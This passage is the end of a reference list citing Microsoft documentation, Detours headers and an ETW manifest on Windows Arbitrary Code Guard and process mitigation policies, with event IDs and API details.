13. microsoft/Detours. [detours.h](https://github.com/microsoft/Detours/blob/master/src/detours.h): ERROR_DYNAMIC_CODE_BLOCKED 1655L with message text.
14. Microsoft Learn. [Protect devices from exploits, Microsoft Defender for Endpoint](https://learn.microsoft.com/en-us/defender-endpoint/exploit-protection): "Review exploit protection events in Windows Event Viewer". Security-Mitigations event 1 is ACG audit, event 2 is ACG enforce.
15. repnz/etw-providers-docs. [Microsoft-Windows-Security-Mitigations manifest](https://github.com/repnz/etw-providers-docs/blob/master/Manifests-Win10-17134/Microsoft-Windows-Security-Mitigations.xml): GUID fae10392-f0af-4ac0-b8ff-9f4d920c3cdf; events 1 and 2 on task 1, KERNEL_MITIGATION_TASK_PROHIBIT_DYNAMIC_CODE.
16. Microsoft Learn. [PROCESS_MITIGATION_POLICY enumeration (winnt.h)](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ne-winnt-process_mitigation_policy).
17. Microsoft Learn. [GetProcessMitigationPolicy function (processthreadsapi.h)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getprocessmitigationpolicy).
18. Microsoft Learn. [NtSetInformationProcess (winternl.h)](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntsetinformationprocess).
19. Microsoft Learn. [NtQueryInformationProcess (winternl.h)](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess): Process Mitigation Policy information class (ProcessMitigationPolicy = 52).
